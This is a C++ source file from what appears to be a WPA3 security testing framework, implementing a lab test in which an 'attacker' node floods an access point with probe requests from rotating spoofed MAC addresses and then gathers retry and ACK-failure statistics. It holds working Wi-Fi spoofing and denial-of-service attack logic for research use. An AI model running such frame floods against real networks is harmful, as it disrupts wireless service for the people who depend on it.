#include "attacks/DoS_hard/dos_results.h"
#include "attacks/mc_mitm/MonitorSocket.h"
#include "config/RunStatus.h"
#include "interrupt.h"
#include "logger/log.h"
#include "net_parser/channel_defs.h"
#include "net_parser/dot11/data.h"
#include "observer/tshark_wrapper.h"
#include "setup/program.h"
#include "system/firmware/ath9k_htc.h"
#include "system/hw_capabilities.h"

using namespace std;

namespace wpa3_tester::ath_masker_test {

void setup_attack(RunStatus &rs) {
	program::start(rs, "ap");
	rs.process_manager.wait_for("ap", "AP-ENABLED", chrono::seconds(40));
}

void run_attack(RunStatus &rs) {
	rs.start_observers();
	const int test_count = rs.config().at("attack_config").at("test_mac_count").get<int>();
	const auto att = rs.get_actor("attacker");
	const auto ap = rs.get_actor("ap");

	const MonitorSocket sender(att.get(SK::iface), att[SK::netns]);
	const MacAddr ap_mac = ap.get(SK::mac);

	for(int i = 0; i < test_count; ++i) {
		const MacAddr ath_mac = firmware::get_rotating_ath_masker_mac(att.get(SK::mac));
		const frame_raw_t probe =
			dot11::make_probe_request(MacAddr::broadcast(), ath_mac, 0, {}, dot11::PROBE_REQ_RATES_1_2_5_5_11, ap_mac);

		try {
			sender.send(probe, Channel{});
		} catch(const run_err &e) { log(LogLevel::ERROR, "PCAP Error: {}", e.what()); } catch(const exception &e) {
			log(LogLevel::ERROR, "General Error: {}", e.what());
		}

		interruptible_sleep(chrono::milliseconds(10)); // FIXME hardcded
	}
	interruptible_sleep(chrono::seconds(10)); // FIXME hardcded
}

void stats(const RunStatus &rs) {
	observer::tshark::generate_time_series_retry_graph(rs, "attacker");
	dos_results::add_ack_fail_stats(rs);
}
}
